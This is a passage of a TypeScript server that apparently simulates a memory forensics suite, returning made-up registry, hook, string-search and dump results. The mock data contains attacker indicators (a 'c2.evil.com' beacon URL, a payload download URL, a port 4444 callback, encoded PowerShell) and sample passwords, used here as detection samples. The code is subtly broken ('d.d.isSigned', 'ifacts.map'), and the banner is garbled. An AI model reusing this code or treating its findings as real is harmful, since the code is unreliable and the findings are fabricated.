      description: 'Create timeline of various artifacts',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'screenshot', category: 'gui',
      description: 'Save a screenshot of the desktop',
      version: '3.0', author: 'Michael Ligh',
      outputFormat: 'image', requiredProfile: 'Win10x64_19041',
      dependencies: ['PIL']
    },
    {
      name: 'clipboard', category: 'gui',
      description: 'Extract clipboard contents from memory',
      version: '3.0', author: 'Michael Hale Ligh',
      outputFormat: 'text', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'console', category: 'gui',
      description: 'Extract command history from cmd.exe processes',
      version: '3.0', author: 'Michael Hale Ligh',
      outputFormat: 'text', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'envars', category: 'misc',
      description: 'Display process environment variables',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'getservicesids', category: 'misc',
      description: 'Get services SID from registry',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'printkey', category: 'registry',
      description: 'Print registry key and subkeys',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'tree', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'hivelist', category: 'registry',
      description: 'List registry hives present in memory',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'userassist', category: 'registry',
      description: 'Parse UserAssist registry keys',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'shimcache', category: 'registry',
      description: 'Parse Application Compatibility Shim Cache',
      version: '3.0', author: 'Andrew Case',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'shellbags', category: 'registry',
      description: 'Parse Shellbag information from registry',
      version: '3.0', author: 'Andrew Case',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    },
    {
      name: 'iehistory', category: 'browser',
      description: 'Parse Internet Explorer history',
      version: '3.0', author: 'AAron Walters',
      outputFormat: 'table', requiredProfile: 'Win10x64_19041',
      dependencies: []
    }
  ];
}

function generateMockRegistryAnalysis(): RegistryHiveAnalysis[] {
  return [
    {
      hiveName: 'SAM', hivePath: '\\Registry\\Machine\\Sam\\Sam',
      lastWriteTime: '2024-01-15T06:23:15.000Z', size: 65536,
      keysAnalyzed: 45,
      findings: [
        {
          keyPath: 'SAM\\Domains\\Account\\Users\\000001F4',
          valueName: 'F', valueType: 'REG_BINARY',
          valueData: 'Binary user account data for Administrator',
          category: 'credentials', severity: 'high',
          description: 'Contains NTLM password hash for Administrator account'
        },
        {
          keyPath: 'SAM\\Domains\\Account\\Users\\Names',
          valueName: 'Administrator', valueType: 'REG_SZ',
          valueData: 'RID: 0x1F4',
          category: 'artifacts', severity: 'info',
          description: 'Username to RID mapping'
        }
      ],
      suspiciousEntries: [
        {
          keyPath: 'SAM\\Domains\\Account\\Users',
          valueName: '[Hidden User]', valueData: '$ecure$',
          indicatorType: 'Backdoor Account', mitreTechnique: 'T1136.001',
          confidence: 85
        }
      ]
    },
    {
      hiveName: 'SYSTEM', hivePath: '\\Registry\\Machine\\System',
      lastWriteTime: '2024-01-15T07:18:00.000Z', size: 10485760,
      keysAnalyzed: 234,
      findings: [
        {
          keyPath: 'SYSTEM\\CurrentControlSet\\Services\\HookDriver',
          valueName: 'ImagePath', valueType: 'REG_EXPAND_SZ',
          valueData: '\\??\\C:\\Windows\\Temp\\hookdrv.sys',
          category: 'persistence', severity: 'critical',
          description: 'Malicious driver service pointing to temp directory'
        },
        {
          keyPath: 'SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management',
          valueName: 'BootExecute', valueType: 'REG_MULTI_SZ',
          valueData: 'autocheck autochk *',
          category: 'persistence', severity: 'info',
          description: 'Normal boot execute configuration'
        },
        {
          keyPath: 'SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest',
          valueName: 'UseLogonCredential', valueType: 'REG_DWORD',
          valueData: '1',
          category: 'credentials', severity: 'high',
          description: 'WDigest clear text credentials enabled - allows plaintext credential extraction'
        }
      ],
      suspiciousEntries: [
        {
          keyPath: 'SYSTEM\\CurrentControlSet\\Services',
          valueName: 'HookDriver', valueData: 'Legitimate Display Driver',
          indicatorType: 'Malicious Service', mitreTechnique: 'T1543.003',
          confidence: 95
        },
        {
          keyPath: 'SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\Winstations\\RDP-Tcp',
          valueName: 'UserAuthentication', valueData: '0',
          indicatorType: 'RDP Hardening Bypass', mitreTechnique: 'T1021.001',
          confidence: 78
        }
      ]
    },
    {
      hiveName: 'SOFTWARE', hivePath: '\\Registry\\Machine\\Software',
      lastWriteTime: '2024-01-15T07:18:00.000Z', size: 52428800,
      keysAnalyzed: 567,
      findings: [
        {
          keyPath: 'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run',
          valueName: 'WindowsUpdate', valueType: 'REG_SZ',
          valueData: 'C:\\Users\\Public\\update.exe',
          category: 'persistence', severity: 'critical',
          description: 'Suspicious Run key pointing to public directory executable'
        },
        {
          keyPath: 'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall',
          valueName: 'UpdateManager', valueType: 'REG_SZ',
          valueData: 'C:\\Users\\Public\\update.exe /uninstall',
          category: 'persistence', severity: 'high',
          description: 'Fake uninstall entry for persistence'
        },
        {
          keyPath: 'SOFTWARE\\Classes\\exefile\\shell\\open\\command',
          valueName: '(Default)', valueType: 'REG_SZ',
          valueData: '"%1" %*',
          category: 'persistence', severity: 'info',
          description: 'Default exe file handler (currently clean)'
        },
        {
          keyPath: 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
          valueName: 'Shell', valueType: 'REG_SZ',
          valueData: 'explorer.exe',
          category: 'configuration', severity: 'info',
          description: 'Windows shell configuration (currently clean)'
        },
        {
          keyPath: 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon',
          valueName: 'Userinit', valueType: 'REG_SZ',
          valueData: 'C:\\Windows\\system32\\userinit.exe,',
          category: 'configuration', severity: 'info',
          description: 'Userinit configuration (currently clean)'
        }
      ],
      suspiciousEntries: [
        {
          keyPath: 'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run',
          valueName: 'WindowsUpdate', valueData: 'C:\\Users\\Public\\update.exe',
          indicatorType: 'Registry Run Key', mitreTechnique: 'T1547.001',
          confidence: 98
        },
        {
          keyPath: 'SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce',
          valueName: 'PostUpdate', valueData: 'powershell -enc <encoded_command>',
          indicatorType: 'Encoded PowerShell Execution', mitreTechnique: 'T1059.001',
          confidence: 92
        }
      ]
    },
    {
      hiveName: 'SECURITY', hivePath: '\\Registry\\Machine\\Security',
      lastWriteTime: '2024-01-15T06:23:15.000Z', size: 262144,
      keysAnalyzed: 23,
      findings: [
        {
          keyPath: 'SECURITY\\Policy\\Secrets',
          valueName: '$MACHINE.ACC', valueType: 'REG_BINARY',
          valueData: 'Machine account credential data',
          category: 'credentials', severity: 'high',
          description: 'Contains machine account password hash'
        }
      ],
      suspiciousEntries: []
    },
    {
      hiveName: 'NTUSER.DAT', hivePath: '\\Registry\\User\\S-1-5-21-...-500',
      lastWriteTime: '2024-01-15T08:00:00.000Z', size: 10485760,
      keysAnalyzed: 189,
      findings: [
        {
          keyPath: 'Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs',
          valueName: '1', valueType: 'REG_BINARY',
          valueData: 'payload.exe',
          category: 'artifacts', severity: 'medium',
          description: 'Recently accessed document references payload.exe'
        },
        {
          keyPath: 'Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU',
          valueName: 'a', valueType: 'REG_SZ',
          valueData: 'powershell -c "Invoke-WebRequest ..."',
          category: 'artifacts', severity: 'high',
          description: 'Run dialog history shows suspicious PowerShell command'
        },
        {
          keyPath: 'Software\\Microsoft\\Terminal Server Client\\Servers',
          valueName: '192.168.1.50', valueType: 'REG_DWORD',
          valueData: '0x0000000A',
          category: 'artifacts', severity: 'info',
          description: 'RDP connection hint to internal server'
        }
      ],
      suspiciousEntries: [
        {
          keyPath: 'Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU',
          valueName: 'a', valueData: 'powershell -c "Invoke-WebRequest ..."',
          indicatorType: 'Command History Artifact', mitreTechnique: 'T1059.001',
          confidence: 88
        }
      ]
    }
  ];
}

function generateMockHookDetections(): HookDetectionResult[] {
  return [
    {
      processId: 9999, processName: 'update.exe',
      hooks: [
        {
          type: 'iat', moduleName: 'ntdll.dll', functionName: 'NtCreateFile',
          originalAddress: '0x7FF900012345', hookedAddress: '0x7FFA00001234',
          hookType: 'IAT Entry Redirection', detectionMethod: 'IAT Comparison',
          severity: 'high', description: 'Import Address Table entry for NtCreateFile redirected to suspicious.dll'
        },
        {
          type: 'iat', moduleName: 'ntdll.dll', functionName: 'NtQueryDirectoryFile',
          originalAddress: '0x7FF900012456', hookedAddress: '0x7FFA00005678',
          hookType: 'IAT Entry Redirection', detectionMethod: 'IAT Comparison',
          severity: 'high', description: 'IAT entry for NtQueryDirectoryFile hooked - possible file hiding'
        },
        {
          type: 'inline', moduleName: 'kernel32.dll', functionName: 'CreateProcessInternalW',
          originalAddress: '0x7FF901023456', hookedAddress: '0x7FFA0000ABCD',
          hookType: 'Inline Hook (Trampoline)', detectionMethod: 'Byte Pattern Analysis',
          severity: 'critical', description: 'Inline hook on CreateProcessInternalW - process creation interception'
        },
        {
          type: 'inline', moduleName: 'kernel32.dll', functionName: 'WriteProcessMemory',
          originalAddress: '0x7FF901023789', hookedAddress: '0x7FFA0000DEF0',
          hookType: 'Inline Hook (Trampoline)', detectionMethod: 'Byte Pattern Analysis',
          severity: 'high', description: 'Inline hook on WriteProcessMemory - injection monitoring/bypass'
        }
      ],
      summary: { iatHooks: 2, inlineHooks: 2, kernelHooks: 0, totalSuspicious: 4 }
    },
    {
      processId: 1244, processName: 'explorer.exe',
      hooks: [
        {
          type: 'inline', moduleName: 'user32.dll', functionName: 'SetWindowsHookExW',
          originalAddress: '0x7FF904012345', hookedAddress: '0x7FFA0000FEED',
          hookType: 'Inline Hook (Trampoline)', detectionMethod: 'Byte Pattern Analysis',
          severity: 'medium', description: 'Possible global message hook installation'
        }
      ],
      summary: { iatHooks: 0, inlineHooks: 1, kernelHooks: 0, totalSuspicious: 1 }
    },
    {
      processId: 884, processName: 'lsass.exe',
      hooks: [],
      summary: { iatHooks: 0, inlineHooks: 0, kernelHooks: 0, totalSuspicious: 0 }
    },
    {
      processId: 4, processName: 'System',
      hooks: [
        {
          type: 'kernel', moduleName: 'ntoskrnl.exe', functionName: 'NtQueryDirectoryFile',
          originalAddress: '0xFFFFF80000012345', hookedAddress: '0xFFFFF80456700000',
          hookType: 'SSDT Modification', detectionMethod: 'SSDT Table Walk',
          severity: 'critical', description: 'SSDT entry for NtQueryDirectoryFile hooked by hookdrv.sys'
        },
        {
          type: 'inline_kernel', moduleName: 'kbdclass.sys', functionName: 'DispatchDeviceControl',
          originalAddress: '0xFFFFF80567810000', hookedAddress: '0xFFFFF80456700000',
          hookType: 'IRP Handler Hook', detectionMethod: 'Driver IRP Table Analysis',
          severity: 'high', description: 'Keyboard class driver IRP handler hooked - possible keylogger'
        }
      ],
      summary: { iatHooks: 0, inlineHooks: 0, kernelHooks: 2, totalSuspicious: 2 }
    }
  ];
}

function generateMockStringSearchResults(pattern: string): StringSearchResult {
  const matches: StringMatch[] = [];
  
  if (pattern.toLowerCase().includes('password') || pattern.toLowerCase().includes('pass')) {
    matches.push(
      { address: '0x7FFA00001000', context: '...Password=P@ssw0rd123!...', region: 'update.exe+0x1000', encoding: 'ascii', probability: 0.98 },
      { address: '0x7FFA00002000', context: '...DB_PASSWORD=MySQL_Root_Pass#99...', region: 'update.exe+0x2000', encoding: 'ascii', probability: 0.95 },
      { address: '0x7FFA00003000', context: '...P\x00a\x00s\x00s\x00w\x00o\x00r\x00d\x00=\x00S\x00e\x00c\x00r\x00e\x00t\x00!', region: 'update.exe+0x3000', encoding: 'unicode', probability: 0.97 }
    );
  }
  
  if (pattern.toLowerCase().includes('http') || pattern.toLowerCase().includes('url')) {
    matches.push(
      { address: '0x7FFA00004000', context: '...http://192.168.1.100/payload.exe...', region: 'update.exe+0x4000', encoding: 'ascii', probability: 0.99 },
      { address: '0x7FFA00005000', context: '...https://c2.evil.com/beacon...', region: 'update.exe+0x5000', encoding: 'ascii', probability: 0.94 },
      { address: '0x7FFA00006000', context: '...h\x00t\x00t\x00p\x00:\x00/\x00/\x004\x005\x00.\x003\x003\x00.\x003\x002\x00.\x001\x005\x006\x00:\x004\x004\x004\x004\x00...', region: 'update.exe+0x6000', encoding: 'unicode', probability: 0.96 }
    );
  }
  
  if (pattern.toLowerCase().includes('ip') || pattern.includes('.')) {
    matches.push(
      { address: '0x7FFA00007000', context: '...Connecting to 45.33.32.156:4444...', region: 'update.exe+0x7000', encoding: 'ascii', probability: 0.97 },
      { address: '0x7FFA00008000', context: '...DNS: 8.8.8.8, 8.8.4.4...', region: 'update.exe+0x8000', encoding: 'ascii', probability: 0.85 }
    );
  }
  
  if (matches.length === 0) {
    matches.push(
      { address: '0x7FFA00009000', context: `...Found match for "${pattern}" in memory region...`, region: 'update.exe+0x9000', encoding: 'ascii', probability: 0.75 }
    );
  }
  
  return {
    pattern,
    matches,
    totalMatches: matches.length,
    searchTime: Math.random() * 2 + 0.5,
    regionsSearched: Math.floor(Math.random() * 50) + 10
  };
}

function generateMockProcessDump(pid: number): ProcessMemoryDump {
  const regions: MemoryRegion[] = [];
  const baseAddresses = ['0x0000000000400000', '0x0000000000500000', '0x000000007FF90000', '0x000000007FFA0000'];
  const protections = ['PAGE_EXECUTE_READWRITE', 'PAGE_EXECUTE_READ', 'PAGE_READONLY', 'PAGE_READWRITE'];
  const types = ['MEM_IMAGE', 'MEM_PRIVATE', 'MEM_MAPPED'];
  const states = ['MEM_COMMIT', 'MEM_RESERVE'];
  const modules = ['update.exe', 'ntdll.dll', 'kernel32.dll', 'suspicious.dll', null];
  
  for (let i = 0; i < 8; i++) {
    regions.push({
      baseAddress: baseAddresses[i % baseAddresses.length],
      size: Math.floor(Math.random() * 1048576) + 4096,
      protection: protections[i % protections.length],
      type: types[i % types.length],
      state: states[i % states.length],
      containsExecutable: i < 3,
      module: modules[i % modules.length],
      contentPreview: `Region ${i + 1} content preview: ${Math.random() > 0.5 ? 'Code section with function prologues...' : 'Data section with strings and structures...'}`
    });
  }
  
  return {
    processId: pid,
    processName: pid === 9999 ? 'update.exe' : `process_${pid}.exe`,
    regions,
    totalSize: regions.reduce((sum, r) => sum + r.size, 0),
    dumpTimestamp: new Date().toISOString(),
    hash: {
      md5: 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4',
      sha256: 'abcd1234ef567890abcd1234ef567890abcd1234ef567890abcd1234ef567890ab'
    }
  };
}

function generateMockDumpMetadata(): DumpMetadata {
  return {
    fileName: 'memory_dump_20240115.raw',
    fileSize: 17179869184,
    creationDate: '2024-01-15T10:00:00.000Z',
    machineGuid: '{12345678-1234-ABCD-EF01-123456789ABC}',
    numberOfProcessors: 8,
    pageSize: 4096,
    physicalMemoryRange: { start: '0x0000000000010000', end: '0x0000040000000000' },
    validDump: true,
    dumpFormat: 'Raw (WinPMEM/DumpIt)',
    compressionRatio: 0.42,
    checksum: {
      md5: 'f1e2d3c4b5a6f1e2d3c4b5a6f1e2d3c4',
      sha256: 'fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210'
    },
    headerInfo: {
      'Signature': 'DUMP',
      'ValidDump': '0x45475544',
      'MajorVersion': '0xE1',
      'MinorVersion': '0x93',
      'DirectoryTableBase': '0x1AA000',
      'PfnDataBase': '0xC0500000',
      'PsLoadedModuleList': '0xFFFFF8000003A0A0',
      'PsActiveProcessHead': '0xFFFFF8000003C100',
      'MachineImageType': 'AMD64',
      'NumberProcessors': '8',
      'ProductType': 'NT Workstation',
      'MajorPlatformVersion': '10',
      'MinorPlatformVersion': '0',
      'BuildNumber': '19041'
    },
    structureValidation: [
      { structure: '_EPROCESS', offset: '0x0000', size: 1184, valid: true, expectedSignature: 'PROC', actualSignature: 'PROC' },
      { structure: '_ETHREAD', offset: '0x0000', size: 1296, valid: true, expectedSignature: 'THRD', actualSignature: 'THRD' },
      { structure: '_KTHREAD', offset: '0x0000', size: 960, valid: true, expectedSignature: 'KTHR', actualSignature: 'KTHR' },
      { structure: '_OBJECT_HEADER', offset: '0x0000', size: 112, valid: true, expectedSignature: 'OBJH', actualSignature: 'OBJH' },
      { structure: '_MMVAD', offset: '0x0000', size: 128, valid: true, expectedSignature: 'VAD ', actualSignature: 'VAD ' },
      { structure: '_CM_KEY_BODY', offset: '0x0000', size: 80, valid: true, expectedSignature: 'KEY ', actualSignature: 'KEY ' },
      { structure: '_FILE_OBJECT', offset: '0x0000', size: 216, valid: true, expectedSignature: 'FILE', actualSignature: 'FILE' },
      { structure: '_DRIVER_OBJECT', offset: '0x0000', size: 304, valid: true, expectedSignature: 'DRVR', actualSignature: 'DRVR' }
    ]
  };
}

// ============================================================================
// HELPER FUNCTIONS
// ============================================================================

function createResponse<T>(data: T, module?: string): ApiResponse<T> {
  return {
    success: true,
    data,
    timestamp: new Date().toISOString(),
    module
  };
}

function createError(message: string, module?: string): ApiResponse {
  return {
    success: false,
    error: message,
    timestamp: new Date().toISOString(),
    module
  };
}

// ============================================================================
// SERVER SETUP
// ============================================================================

const server = Bun.serve({
  port: 3099,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const method = req.method;
    
    try {
      // Health check endpoint
      if (method === 'GET' && url.pathname === '/health') {
        return Response.json(createResponse({
          status: 'healthy',
          uptime: process.uptime(),
          timestamp: new Date().toISOString(),
          version: '1.0.0',
          service: 'Memory Forensics Suite',
          capabilities: [
            'process_listing',
            'memory_dump',
            'network_analysis',
            'module_enumeration',
            'handle_enumeration',
            'registry_analysis',
            'credential_extraction',
            'timeline_generation',
            'malware_scanning',
            'hook_detection',
            'driver_analysis',
            'string_search',
            'prefetch_analysis',
            'browser_artifacts',
            'volatility_compatibility'
          ]
        }, 'Health'));
      }

      // List available plugins
      if (method === 'GET' && url.pathname === '/api/plugins') {
        const plugins = generateMockPlugins();
        return Response.json(createResponse({
          totalPlugins: plugins.length,
          categories: [...new Set(plugins.map(p => p.category))],
          plugins
        }, 'Plugins'));
      }

      // POST endpoints require JSON body parsing
      if (method === 'POST') {
        let body = {};
        try {
          body = await req.json();
        } catch {
          body = {};
        }

        // Process Listing
        if (url.pathname === '/api/processes') {
          const processes = generateMockProcesses();
          return Response.json(createResponse({
            totalProcesses: processes.length,
            summary: {
              systemProcesses: processes.filter(p => p.user.includes('SYSTEM')).length,
              userProcesses: processes.filter(p => !p.user.includes('SYSTEM')).length,
              suspiciousProcesses: processes.filter(p => 
                p.name === 'update.exe' || p.commandLine.includes('Invoke-WebRequest')
              ).length,
              totalMemoryUsage: processes.reduce((sum, p) => sum + p.memoryUsage.workingSet, 0),
              totalHandles: processes.reduce((sum, p) => sum + p.handles, 0),
              totalThreads: processes.reduce((sum, p) => sum + p.threads, 0)
            },
            processes
          }, 'ProcessListing'));
        }

        // Process Memory Dump
        if (url.pathname === '/api/process-dump') {
          const pid = (body as { pid?: number }).pid || 9999;
          const dump = generateMockProcessDump(pid);
          return Response.json(createResponse(dump, 'ProcessDump'));
        }

        // Network Connections
        if (url.pathname === '/api/network') {
          const connections = generateMockNetworkConnections();
          return Response.json(createResponse({
            totalConnections: connections.length,
            summary: {
              establishedConnections: connections.filter(c => c.state === 'ESTABLISHED').length,
              listeningConnections: connections.filter(c => c.state === 'LISTENING').length,
              tcpConnections: connections.filter(c => c.protocol === 'TCP').length,
              udpConnections: connections.filter(c => c.protocol === 'UDP').length,
              loopbackConnections: connections.filter(c => c.isLoopback).length,
              externalConnections: connections.filter(c => !c.isLoopback).length,
              suspiciousConnections: connections.filter(c =>
                c.remotePort === 4444 || c.processName === 'update.exe'
              ).length,
              totalBytesSent: connections.reduce((sum, c) => sum + c.bytesSent, 0),
              totalBytesReceived: connections.reduce((sum, c) => sum + c.bytesReceived, 0)
            },
            connections
          }, 'NetworkAnalysis'));
        }

        // Module/DLL Enumeration
        if (url.pathname === '/api/modules') {
          const modules = generateMockModules();
          return Response.json(createResponse({
            totalModules: modules.length,
            summary: {
              signedModules: modules.filter(m => m.isSigned).length,
              unsignedModules: modules.filter(m => !m.isSigned).length,
              highEntropyModules: modules.filter(m => m.entropy > 7).length,
              suspiciousModules: modules.filter(m => !m.isSigned || m.entropy > 7).length,
              totalImports: modules.reduce((sum, m) => sum + m.imports.length, 0),
              totalExports: modules.reduce((sum, m) => sum + m.exports, 0)
            },
            modules
          }, 'ModuleEnumeration'));
        }

        // Handle Enumeration
        if (url.pathname === '/api/handles') {
          const handles = generateMockHandles();
          return Response.json(createResponse({
            totalHandles: handles.length,
            summary: {
              fileHandles: handles.filter(h => h.type === 'File').length,
              keyHandles: handles.filter(h => h.type === 'Key').length,
              mutantHandles: handles.filter(h => h.type === 'Mutant').length,
              eventHandles: handles.filter(h => h.type === 'Event').length,
              processHandles: handles.filter(h => h.type === 'Process').length,
              threadHandles: handles.filter(h => h.type === 'Thread').length,
              sectionHandles: handles.filter(h => h.type === 'Section').length,
              alpcHandles: handles.filter(h => h.type === 'ALPC Port').length,
              suspiciousHandles: handles.filter(h => 
                (h.details as Record<string, unknown>).suspicious === true ||
                h.name.toLowerCase().includes('malware') ||
                h.name.toLowerCase().includes('beacon')
              ).length
            },
            handles
          }, 'HandleEnumeration'));
        }

        // Registry Hive Analysis
        if (url.pathname === '/api/registry') {
          const hives = generateMockRegistryAnalysis();
          return Response.json(createResponse({
            totalHives: hives.length,
            summary: {
              totalKeysAnalyzed: hives.reduce((sum, h) => sum + h.keysAnalyzed, 0),
              totalFindings: hives.reduce((sum, h) => sum + h.findings.length, 0),
              totalSuspiciousEntries: hives.reduce((sum, h) => sum + h.suspiciousEntries.length, 0),
              criticalFindings: hives.flatMap(h => h.findings).filter(f => f.severity === 'critical').length,
              highFindings: hives.flatMap(h => h.findings).filter(f => f.severity === 'high').length,
              persistenceFindings: hives.flatMap(h => h.findings).filter(f => f.category === 'persistence').length,
              credentialFindings: hives.flatMap(h => h.findings).filter(f => f.category === 'credentials').length
            },
            hives
          }, 'RegistryAnalysis'));
        }

        // Credential Extraction
        if (url.pathname === '/api/credentials') {
          const credentials = generateMockCredentials();
          return Response.json(createResponse({
            totalCredentials: credentials.length,
            summary: {
              ntlmCredentials: credentials.filter(c => c.type === 'ntlm').length,
              kerberosTickets: credentials.filter(c => c.type === 'kerberos').length,
              plaintextPasswords: credentials.filter(c => c.type === 'plaintext').length,
              dpapiKeys: credentials.filter(c => c.type === 'dpapi').length,
              wifiPasswords: credentials.filter(c => c.type === 'wifi').length,
              browserCredentials: credentials.filter(c => c.type === 'browser').length
            },
            warning: 'This is simulated data for educational purposes only. Real credential extraction requires proper authorization.',
            credentials
          }, 'CredentialExtraction'));
        }

        // Timeline Generation
        if (url.pathname === '/api/timeline') {
          const events = generateMockTimeline();
          return Response.json(createResponse({
            totalEvents: events.length,
            timeRange: {
              earliest: events[0]?.timestamp,
              latest: events[events.length - 1]?.timestamp
            },
            summary: {
              processCreationEvents: events.filter(e => e.eventType === 'process_create').length,
              processTerminationEvents: events.filter(e => e.eventType === 'process_terminate').length,
              networkEvents: events.filter(e => e.eventType === 'network_connect').length,
              registryEvents: events.filter(e => e.eventType === 'registry_modify').length,
              infoEvents: events.filter(e => e.severity === 'info').length,
              suspiciousEvents: events.filter(e => e.severity === 'suspicious').length,
              maliciousEvents: events.filter(e => e.severity === 'malicious').length
            },
            events
          }, 'TimelineGeneration'));
        }

        // Malware Indicator Scan
        if (url.pathname === '/api/scan-malware') {
          const indicators = generateMockMalwareIndicators();
          return Response.json(createResponse({
            totalIndicators: indicators.length,
            scanTimestamp: new Date().toISOString(),
            summary: {
              criticalIndicators: indicators.filter(i => i.severity === 'critical').length,
              highIndicators: indicators.filter(i => i.severity === 'high').length,
              mediumIndicators: indicators.filter(i => i.severity === 'medium').length,
              lowIndicators: indicators.filter(i => i.severity === 'low').length,
              averageConfidence: Math.round(indicators.reduce((sum, i) => sum + i.confidence, 0) / indicators.length),
              uniqueCategories: [...new Set(indicators.map(i => i.category))],
              uniqueMitreTechniques: [...new Set(indicators.map(i => i.mitreAttack))]
            },
            recommendations: [
              'Isolate the affected system from the network immediately',
              'Acquire a full memory image for offline analysis',
              'Preserve volatile evidence before shutting down',
              'Review all processes spawned after initial compromise time',
              'Check for lateral movement indicators across the network',
              'Validate all persistence mechanisms identified',
              'Collect and analyze dropped files for malware signatures',
              'Interview users about suspicious activities around the timeline'
            ],
            indicators
          }, 'MalwareScan'));
        }

        // Hook Detection
        if (url.pathname === '/api/hooks') {
          const detections = generateMockHookDetections();
          return Response.json(createResponse({
            totalProcessesScanned: detections.length,
            summary: {
              processesWithHooks: detections.filter(d => d.summary.totalSuspicious > 0).length,
              totalIATHooks: detections.reduce((sum, d) => sum + d.summary.iatHooks, 0),
              totalInlineHooks: detections.reduce((sum, d) => sum + d.summary.inlineHooks, 0),
              totalKernelHooks: detections.reduce((sum, d) => sum + d.summary.kernelHooks, 0),
              totalSuspiciousHooks: detections.reduce((sum, d) => sum + d.summary.totalSuspicious, 0)
            },
            detections
          }, 'HookDetection'));
        }

        // Driver Analysis
        if (url.pathname === '/api/drivers') {
          const drivers = generateMockDrivers();
          return Response.json(createResponse({
            totalDrivers: drivers.length,
            summary: {
              signedDrivers: drivers.filter(d => d.isSigned).length,
              unsignedDrivers: drivers.filter(d => !d.d.isSigned).length,
              suspiciousDrivers: drivers.filter(d => d.suspicionScore > 50).length,
              highRiskDrivers: drivers.filter(d => d.suspicionScore > 80).length,
              driversWithHooks: drivers.filter(d => d.irpTable.some(irp => irp.isHooked)).length,
              totalDevices: drivers.reduce((sum, d) => sum + d.devices.length, 0)
            },
            warnings: [
              'Unsigned driver detected: hookdrv.sys - possible rootkit component',
              'Keyboard driver IRP handler hooked - investigate for keylogger',
              'Driver loaded from temp directory - highly suspicious'
            ],
            drivers
          }, 'DriverAnalysis'));
        }

        // String Search in Memory
        if (url.pathname === '/api/strings') {
          const pattern = (body as { pattern?: string }).pattern || '';
          if (!pattern) {
            return Response.json(createError('Search pattern is required', 'StringSearch'));
          }
          const results = generateMockStringSearchResults(pattern);
          return Response.json(createResponse(results, 'StringSearch'));
        }

        // Prefetch Analysis
        if (url.pathname === '/api/prefetch') {
          const prefetchData = generateMockPrefetchData();
          return Response.json(createResponse({
            totalEntries: prefetchData.length,
            summary: {
              uniqueExecutables: prefetchData.length,
              totalRuns: prefetchData.reduce((sum, e) => sum + e.runCount, 0),
              mostExecuted: prefetchData.sort((a, b) => b.runCount - a.runCount)[0],
              recentlyExecuted: prefetchData.sort((a, b) => 
                new Date(b.lastRunTime).getTime() - new Date(a.lastRunTime).getTime()
              )[0],
              suspiciousExecutables: prefetchData.filter(e =>
                e.executableName.toUpperCase().includes('UPDATE') ||
                e.executableName.toUpperCase().includes('PROCDUMP')
              )
            },
            prefetchEntries: prefetchData
          }, 'PrefetchAnalysis'));
        }

        // Browser Artifacts
        if (url.pathname === '/api/browser') {
          const artifacts = generateMockBrowserArtifacts();
          return Response.json(createResponse({
            totalArtifacts: artifacts.length,
            browsersAnalyzed: [...new Set(ifacts.map(a => a.browser))],
            summary: {
              totalHistoryEntries: artifacts.filter(a => a.artifactType === 'history')
                .reduce((sum, a) => sum + a.totalEntries, 0),
              totalDownloadEntries: artifacts.filter(a => a.artifactType === 'downloads')
                .reduce((sum, a) => sum + a.totalEntries, 0),
              suspiciousUrls: artifacts.flatMap(a => a.entries).filter(e => e.hidden).length
            },
            artifacts
          }, 'BrowserArtifacts'));
        }

        // Unknown endpoint
        return Response.json(createError(`Endpoint not found: ${method} ${url.pathname}`));
      }

      // Method not allowed for GET requests that aren't health/plugins
      if (method === 'GET') {
        return Response.json(createError(`Endpoint not found: ${url.pathname}`));
      }

      return Response.json(createError('Method not allowed'), { status: 405 });
    } catch (error) {
      console.error('Error processing request:', error);
      return Response.json(createError(`Internal server error: ${(error as Error).message}`), { status: 500 });
    }
  }
});

console.log(`
╔══════════════════════════════════════════════════════════════════╗
║                                                                  ║
║   ███████╗███████╗████████╗██████╗ ██╗  ██╗██╗   ██╗ ██████╗    ║
║   ██╔════╝██╔════╝╚══██╔══╝██╔══██╗██║  ██║██║   ██║██╔═══██╗   ║
║   ███████╗█████╗     ██║   ██████╔╝███████║██║   ██║██║   ██║   ║
║   ╚════██║██╔══╝     ██║   ██╔══██╗██╔══██║██║   ██║██║   ██║   ║
║   ███████║███████╗   ██║   ██║  ██║██║  ██║╚██████╔╝╚██████╔╝   ║
║   ╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝    ║
║                                                                  ║
║                   MEMORY FORENSICS SUITE v1.0.0                  ║
║                    SECURITI Security Platform                     ║
║                                                                  ║
╠══════════════════════════════════════════════════════════════════╣
║  Features:                                                       ║
║  ✓ Process Listing & Memory Dump                                 ║
║  ✓ Network Connection Analysis                                   ║
║  ✓ DLL/Module Enumeration                                        ║
║  ✓ Handle Enumeration                                            ║
